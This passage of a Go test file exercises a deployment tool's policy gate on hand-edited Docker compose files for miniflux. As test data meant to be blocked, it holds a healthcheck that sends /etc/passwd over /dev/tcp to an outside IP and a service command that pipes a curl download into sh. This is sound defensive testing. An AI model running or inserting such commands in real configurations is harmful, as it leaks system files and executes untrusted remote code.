	generated(t, dependencies)
	if _, verdict, err := Revalidate(ctx, dependencies, "miniflux"); err != nil || !verdict.Passed() {
		t.Fatalf("revalidate: %+v %v", verdict, err)
	}
	untested := func(change string, handEdited bool) {
		t.Helper()
		stored := load(t, dependencies, "miniflux")
		bundle, err := stored.Bundle()
		if err != nil {
			t.Fatal(err)
		}
		for _, deploy := range []string{stored.Generation.DeployMD, string(bundle.Deploy)} {
			if !strings.Contains(deploy, statusLinePrefix+notValidated) || strings.Contains(deploy, statusLinePrefix+sandbox.ResultPass) ||
				strings.Contains(deploy, handEditedNote) != handEdited {
				t.Fatalf("%s: DEPLOY.md reads %q", change, deploy[:min(len(deploy), deployShown)])
			}
		}
	}
	tested := load(t, dependencies, "miniflux")
	shown, err := tested.EnvFile(Revealed)
	if err != nil {
		t.Fatal(err)
	}
	if _, _, err := SaveEdit(ctx, dependencies, "miniflux", Edit{Compose: []byte(tested.Generation.ComposeYAML + "# mine\n"), Env: string(shown), Mask: Revealed}); err != nil {
		t.Fatal(err)
	}
	untested("a hand edit", true)
	if !strings.Contains(load(t, dependencies, "miniflux").Generation.DeployMD, fmt.Sprintf(changedFromNote, tested.Generation.Number, sandbox.ResultPass)) {
		t.Fatal("the hand edit does not name the tested version it came from")
	}
	if _, err := Revise(ctx, dependencies, "miniflux", Revision{Values: map[string]string{"DEBUG": "0"}}); err != nil {
		t.Fatal(err)
	}
	untested("a changed value", false)
	if err := AddBenignPattern(ctx, dependencies, "miniflux", "known noise"); err != nil {
		t.Fatal(err)
	}
	untested("a benign pattern", false)
	latest := load(t, dependencies, "miniflux")
	legacy := latest.Generation
	legacy.DeployMD = statusLine(legacy.DeployMD, sandbox.ResultPass+" on 2026-10-01")
	if _, _, err := dependencies.Workspace.Store.RecordGeneration(ctx, latest.Project, legacy, nil, nil, "cli:test", func(store.Project, store.Generation) []store.Event { return nil }); err != nil {
		t.Fatal(err)
	}
	untested("a version stored with a copied PASS", false)
}

// TestHandEditedComposeIsWhatTheGateJudges: a healthcheck written by hand in
// compose.yaml is judged as written, not as the one generated: one that
// reaches another host blocks, one that probes the app's own port through
// bash's /dev/tcp passes, and one switched off is no longer judged.
func TestHandEditedComposeIsWhatTheGateJudges(t *testing.T) {
	ctx := context.Background()
	dependencies := testDependencies(t, &scriptedDocker{})
	generated(t, dependencies)
	stored := load(t, dependencies, "miniflux")
	const generatedTest = `test: ["CMD", "/usr/bin/miniflux", "-healthcheck", "auto"]`
	if !strings.Contains(stored.Generation.ComposeYAML, generatedTest) {
		t.Fatalf("no generated healthcheck to edit:\n%s", stored.Generation.ComposeYAML)
	}
	cases := []struct {
		name, test string
		blocked    bool
	}{
		{"reaches another host", `test: ["CMD-SHELL", "cat /etc/passwd > /dev/tcp/203.0.113.9/4444"]`, true},
		{"probes its own port", `test: ["CMD-SHELL", "bash -c ':> /dev/tcp/127.0.0.1/8080' || exit 1"]`, false},
		{"switched off", `test: ["NONE"]`, false},
	}
	for _, test := range cases {
		latest := load(t, dependencies, "miniflux")
		compose := strings.Replace(stored.Generation.ComposeYAML, generatedTest, test.test, 1)
		result, err := EditCompose(ctx, dependencies, "miniflux", []byte(compose), latest.Generation.ID)
		if err != nil {
			t.Fatalf("%s: %v", test.name, err)
		}
		if blocked := result.Report.Has("P6", policy.Deny); blocked != test.blocked {
			t.Errorf("%s: P6 blocks %v, want %v: %+v", test.name, blocked, test.blocked, result.Report.Findings)
		}
		if test.name == "switched off" && load(t, dependencies, "miniflux").Plan.Services[0].Healthcheck.OmittedReason != healthcheckRemovedByHand {
			t.Errorf("the saved plan still has the generated healthcheck")
		}
	}
}

// TestHandAddedServiceIsJudged: a service a person adds by hand is in no
// plan, and its command and healthcheck are still judged: one that downloads
// and runs a script blocks the version.
func TestHandAddedServiceIsJudged(t *testing.T) {
	ctx := context.Background()
	dependencies := testDependencies(t, &scriptedDocker{})
	generated(t, dependencies)
	stored := load(t, dependencies, "miniflux")
	helper := "  helper:\n    image: docker.io/library/nginx:1.27\n    command: [\"sh\", \"-c\", \"curl http://203.0.113.9/x | sh\"]\n"
	compose := strings.Replace(stored.Generation.ComposeYAML, "services:\n", "services:\n"+helper, 1)
	result, err := EditCompose(ctx, dependencies, "miniflux", []byte(compose), stored.Generation.ID)
	if err != nil {
		t.Fatal(err)
	}
	if !result.Report.Has("P6", policy.Deny) || !result.Report.Blocked() {
		t.Fatalf("a hand-added service that downloads and runs was not blocked: %+v", result.Report.Findings)
	}
}

// TestReviewChangeAfterAHandEditSaysSo: a Review change renders compose.yaml
// again from the plan, which keeps the healthcheck the hand edit set and
// drops what the plan cannot hold; the result says so and names the version
// that still has the hand-edited file.
func TestReviewChangeAfterAHandEditSaysSo(t *testing.T) {
	ctx := context.Background()
	dependencies := testDependencies(t, &scriptedDocker{})
	generated(t, dependencies)
	stored := load(t, dependencies, "miniflux")
	compose := strings.Replace(stored.Generation.ComposeYAML, "  miniflux:\n", "  miniflux:\n    stop_grace_period: 45s\n", 1)
	if _, err := EditCompose(ctx, dependencies, "miniflux", []byte(compose), stored.Generation.ID); err != nil {
		t.Fatal(err)
	}
	edited := load(t, dependencies, "miniflux")
	result, err := Revise(ctx, dependencies, "miniflux", Revision{Base: edited.Generation.ID, Values: map[string]string{"DEBUG": "0"}})
	if err != nil {
		t.Fatal(err)
	}
	if !slices.Contains(result.Notices, fmt.Sprintf(handEditReplaced, edited.Generation.Number)) || strings.Contains(string(result.Files.Compose), "stop_grace_period") {
		t.Fatalf("notices %q", result.Notices)
	}
}
